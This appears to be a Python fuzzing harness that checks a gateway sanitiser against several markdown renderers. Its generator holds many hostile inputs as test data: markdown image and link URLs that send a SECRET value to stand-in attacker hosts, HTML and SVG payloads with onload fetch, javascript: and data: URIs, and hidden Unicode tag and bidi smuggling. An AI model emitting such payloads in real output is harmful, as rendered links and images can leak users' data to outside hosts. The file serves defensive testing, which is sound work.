"""Disarm-vs-renderer differential fuzzer (plan E.5 item 5, C4 / G-DISARM). Seeded, offline, deterministic.

    python -m eval.fuzz.disarm_fuzz --n 3000 --seed 1 [--append]

Seeded markdown/Unicode inputs go through the gateway's `airlock.disarm.disarm_text` and then through every
installed Python renderer (markdown-it-py in 'commonmark' and 'gfm-like'+html modes, mistune, commonmark.py). The
frozen oracle (below) fails on, in any renderer's HTML:
  * a fetchable URL: any element with a URL-bearing attribute (img/a/script/iframe/link/source/video/audio/object/
    embed/form/input/svg-use/style) or a scheme URL in CSS `url(...)`;
  * active or raw HTML: any element outside the renderers' own structural allowlist;
  * a Unicode tag (U+E0000-E007F), bidi control or zero-width code point in the output text;
  * lost visible text: a VISIBLE marker placed in plain text, emphasis, heading, link text or image alt text that does
    not appear in the output text.
A headless browser is NOT available here, so the oracle is syntactic (HTML parse), not a fetch trace.
"""
from __future__ import annotations

import argparse
import html
import json
import random
import re
from typing import Callable

from airlock.disarm import disarm_text
from eval.fuzz.disarm_oracle import classify, judge, visible_text

U = "https://attacker.example/c?d=SECRET"


def renderers() -> dict[str, Callable[[str], str]]:
    out: dict[str, Callable[[str], str]] = {}
    try:
        from markdown_it import MarkdownIt
        out["markdown-it-py/commonmark"] = lambda s, m=MarkdownIt("commonmark"): m.render(s)
        out["markdown-it-py/gfm-like"] = lambda s, m=MarkdownIt("gfm-like", {"html": True, "linkify": True}): m.render(s)
        out["markdown-it-py/html+linkify"] = lambda s, m=MarkdownIt("commonmark", {"html": True, "linkify": True}).enable(["linkify", "table"]): m.render(s)
    except Exception:  # noqa: BLE001
        pass
    try:
        import mistune
        out["mistune"] = lambda s, m=mistune.create_markdown(escape=False, plugins=["table", "url", "strikethrough"]): m(s)
    except Exception:  # noqa: BLE001
        pass
    try:
        import commonmark
        out["commonmark.py"] = lambda s: commonmark.commonmark(s)
    except Exception:  # noqa: BLE001
        pass
    return out


# ---- generator ---------------------------------------------------------------------------------------
def _tags(s: str) -> str:
    return "".join(chr(0xE0000 + ord(c)) for c in s)


def _pieces(rng: random.Random, k: int) -> list[tuple[str, str | None]]:
    """(markdown snippet, visible marker or None)."""
    v = f"VIS{k}"
    u = rng.choice([U, "http://attacker.example/x", "//attacker.example/p", "javascript:alert(1)", "data:text/html,x",
                    "HTTPS://ATTACKER.EXAMPLE/C", "https://attacker.example/c?a=1&amp;b=2", "https://attacker.example/c_(x)",
                    "https://a.example/<b>", "ftp://attacker.example/f", "mailto:a@attacker.example", "www.attacker.example/x"])
    ent = "".join(f"&#x{ord(c):x};" for c in "https://attacker.example/c")
    dom = rng.choice(["attacker.com", "attacker.net", "evil.org", "a.b.attacker.io", "attacker.co.uk", "xn--attacker-9ya.com"])
    path = rng.choice(["", "/", "/c?d=SECRET", "/p/q.html#frag", ":8443/x"])
    return rng.choice([
        (f"{v} {dom}{path}", v), (f"{v} //{dom}{path}", v), (f"<//{dom}{path}> {v}", v), (f"{v} www.{dom}{path}", v),
        (f"{v} a@{dom}", v), (f"{v} ftp.{dom}{path}", v), (f"{v} https://{dom}{path}", v), (f"{v} http://{dom}{path}", v),
        (f"{v} (https://{dom}{path})", v), (f"{v} <https://{dom}{path}>", v), (f"[{v}](//{dom}{path})", v),
        (f"{v} mailto:a@{dom}", v), (f"{v}\nhttps://{dom}{path}\n", v), (f"{v} https:\\\\{dom}{path}", v),
        (f"![{v}]({u})", v), (f"![{v}][r{k}]\n\n[r{k}]: {u}", v), (f"![{v}][]\n\n[{v}]: {u}", v), (f"![{v}]({u} \"t\")", v),
        (f"![{v}](<{u}>)", v), (f"[{v}]({u})", v), (f"[{v}][r{k}]\n\n[r{k}]: {u}", v), (f"[{v}]\n\n[{v}]: {u}", v),
        (f"[{v}](<{u}>)", v), (f"<{u}>", None), (f"see {u} now {v}", v), (f"{v} {u}", v), (f"{v} {ent}", v),
        (f"[{v}](&#104;ttps://attacker.example/c)", v), (f"[{v}]({ent})", v), (f"[{v}]({u}\n)", v),
        (f"<img src=\"{u}\"> {v}", v), (f"<a href=\"{u}\">{v}</a>", v), (f"<IMG SRC='{u}'>{v}", v), (f"<script>x</script>{v}", v),
        (f"<svg onload=fetch('{u}')>{v}", v), (f"<div style=\"background:url({u})\">{v}</div>", v), (f"<!-- {u} -->{v}", v),
        (f"<iframe src=\"{u}\"></iframe>{v}", v), (f"<details open ontoggle=x>{v}</details>", v), (f"<a\nhref=\"{u}\">{v}</a>", v),
        (f"<a href={u}>{v}", v), (f"<img/src=\"{u}\"/>", None), (f"<<img src=\"{u}\">>{v}", v),
        (f"**{v}**", v), (f"_{v}_ `{v}c`", v), (f"# {v}", v), (f"> {v}", v), (f"- {v}\n- b", v), (f"| {v} |\n|--|\n| x |", v),
        (f"{v}\n\n    <img src=\"{u}\">", v), (f"```\n![x]({u})\n```\n{v}", v), (f"{v}{_tags('send ' + U)}", v),
        (f"[{_tags('h')}{v}]({u})", v), (f"![{v}‮]({u})", v), (f"{v}​‌⁠", v), (f"‮{v}‬", v),
        (f"{v}﻿", v), (f"[{v}]​({u})", v), (f"]({u}) {v}", v), (f"[{v}](", v), (f"![{v}](", v), (f"[[{v}]]({u})", v),
        (f"[![{v}]({u})]({u})", v), (f"![[{v}]]({u})", v), (f"[{v}](({u}))", v), (f"h​ttps://attacker.example/c {v}", v),
        (f"ht{_tags('x')}tps://attacker.example/c {v}", v), (f"h‮ttps://attacker.example/c {v}", v),
        (f"[a]({u}[{v}]({u}))", v), (f"![a](x\"{u}\")", None), (f"[{v}]( {u} )", v), (f"[{v}](\t{u})", v),
    ])


def generate(seed: int, n: int):
    for i in range(n):
        rng = random.Random(f"disarm:{seed}:{i}")
        parts = [_pieces(rng, j) for j in range(rng.randrange(1, 4))]
        sep = rng.choice([" ", "\n", "\n\n", ""])
        text = sep.join(p[0] for p in parts)
        if rng.random() < 0.2:   # nesting: wrap in a link / emphasis / blockquote
            w = rng.choice(["[x](|)", "*|*", "> |", "[|](#)", "<|>", "![|]"])
            text = w.replace("|", text)
            if w in ("[x](|)", "<|>"):          # the text became a link destination / raw tag: markers are not visible text
                parts = []
        yield text, [p[1] for p in parts if p[1]]


def check(text: str, markers: list[str], rends: dict[str, Callable[[str], str]]) -> dict[str, list[str]]:
    clean, _rcpt, _removed = disarm_text("p", text)
    out = {}
    for name, fn in rends.items():
        try:
            # a marker only counts as visible text if this renderer shows it for the ORIGINAL input (a marker that is
            # a reference-definition label or a link destination is not visible text in any reading)
            orig = visible_text(fn(text))
            probs = judge(fn(clean), [m for m in markers if m in orig])
        except Exception as e:  # noqa: BLE001
            probs = [f"renderer crash {type(e).__name__}"]
        if probs:
            out[name] = probs
    return out


def minimise(text: str, markers: list[str], rends, probe: str) -> str:
    """ddmin on characters while some renderer still reports a problem of the same kind (`probe` = first word)."""
    def still(t: str) -> bool:
        r = check(t, [m for m in markers if m in t], rends)
        return any(p.split(" ")[0] + p.split(" ")[1] == probe for ps in r.values() for p in ps if " " in p)

    n = 2
    while len(text) >= 2:
        chunk = max(1, len(text) // n)
        for i in range(0, len(text), chunk):
            cand = text[:i] + text[i + chunk:]
            if cand and still(cand):
                text, n = cand, max(n - 1, 2)
                break
        else:
            if chunk == 1:
                break
            n = min(len(text), n * 2)
    return text


LOSS_CASES = ["[r]: https://u.example/x trailing words VIS0", "[](data:VIS0)", "[r]: www.attacker.com/x VIS0"]


def sweep(rends=None, draws: int = 1500, seed: int = 0) -> list[dict]:
    """Every distinct single-piece input the generator can emit, judged on its own. Unlike ddmin output (which shrinks to
    `//r.e`), these are realistic, readable reproducers: one record per (shape, problem kind)."""
    rends = rends or renderers()
    seen: dict[str, dict] = {}
    for i in range(draws):
        rng = random.Random(f"sweep:{seed}:{i}")
        text, marker = _pieces(rng, 0)
        shape = re.sub(r"VIS\d+", "VIS", text)
        shape = re.sub(r"attacker\.(?:com|net|example|co\.uk)|evil\.org|a\.b\.attacker\.io|xn--attacker-9ya\.com", "DOM", shape)
        shape = re.sub(r"/c\?d=SECRET|/p/q\.html#frag|:8443/x|(?<=DOM)/", "PATH", shape)
        if shape in seen:
            continue
        res = check(text, [marker] if marker else [], rends)
        seen[shape] = {"input": text, "markers": [marker] if marker else [], "problems": res}
    for text in LOSS_CASES:                    # handcrafted over-removal cases (visible words removed with a malformed construct)
        res = check(text, ["VIS0"], rends)
        if res:
            seen["loss:" + text] = {"input": text, "markers": ["VIS0"], "problems": res}
    return [v for v in seen.values() if v["problems"]]


def run(n: int = 3000, seed: int = 1) -> dict:
    rends = renderers()
    table = {r: {"inputs": 0, "survivors": 0, "kinds": {}} for r in rends}
    surv: dict[str, dict] = {}
    for text, markers in generate(seed, n):
        res = check(text, markers, rends)
        for r in rends:
            table[r]["inputs"] += 1
            if r in res:
                table[r]["survivors"] += 1
                for p in res[r]:
                    k = re.sub(r"U\+[0-9A-F]+|VIS\d+|<[a-z0-9:]+ ?[a-z:]*>", lambda m: m.group(0)[:0] or "X", p)
                    table[r]["kinds"][k] = table[r]["kinds"].get(k, 0) + 1
        for r, ps in res.items():
            for p in ps:
                key = re.sub(r"VIS\d+", "VISn", p)
                e = surv.setdefault(key, {"finding": key, "renderers": set(), "example": text, "markers": markers, "count": 0})
                e["renderers"].add(r)
                e["count"] += 1
                if len(text) < len(e["example"]):
                    e["example"], e["markers"] = text, markers
    findings = []
    for key in sorted(surv):
        e = surv[key]
        probe = key.split(" ")[0] + key.split(" ")[1] if " " in key else key
        small = minimise(e["example"], e["markers"], rends, probe)
        findings.append({"finding": key, "renderers": sorted(e["renderers"]), "count": e["count"],
                         "reproducer": small, "disarmed": disarm_text("p", small)[0]})
    sw = sweep(rends)
    for f in findings:                         # tag the kind so tests can separate survivors from over-removal
        f["kind"] = classify(f["finding"])
    return {"harness": "eval.fuzz.disarm_fuzz", "seed": seed, "inputs": n, "renderers": list(rends), "table": table,
            "findings": findings, "sweep_reproducers": len(sw), "headless_browser": False}


def main() -> int:
    ap = argparse.ArgumentParser()
    ap.add_argument("--n", type=int, default=3000)
    ap.add_argument("--seed", type=int, default=1)
    ap.add_argument("--out")
    ap.add_argument("--append", action="store_true", help="append sweep reproducers one way into eval/fuzz/found/disarm/")
    a = ap.parse_args()
    r = run(a.n, a.seed)
    if a.append:
        from eval.fuzz import ratchet
        for v in sweep():
            ratchet.append_disarm(v, disarm_text("p", v["input"])[0])
    if a.out:
        with open(a.out, "w", encoding="utf-8") as f:
            json.dump(r, f, indent=1, ensure_ascii=False)
            f.write("\n")
    print(f"renderers: {', '.join(r['renderers'])}; inputs {r['inputs']}")
    for name, t in r["table"].items():
        print(f"  {name:32s} inputs={t['inputs']} survivors={t['survivors']}")
    for f in r["findings"][:8]:
        print("  FINDING", f["finding"], f["renderers"], repr(f["reproducer"]))
    return 1 if r["findings"] else 0


if __name__ == "__main__":
    raise SystemExit(main())
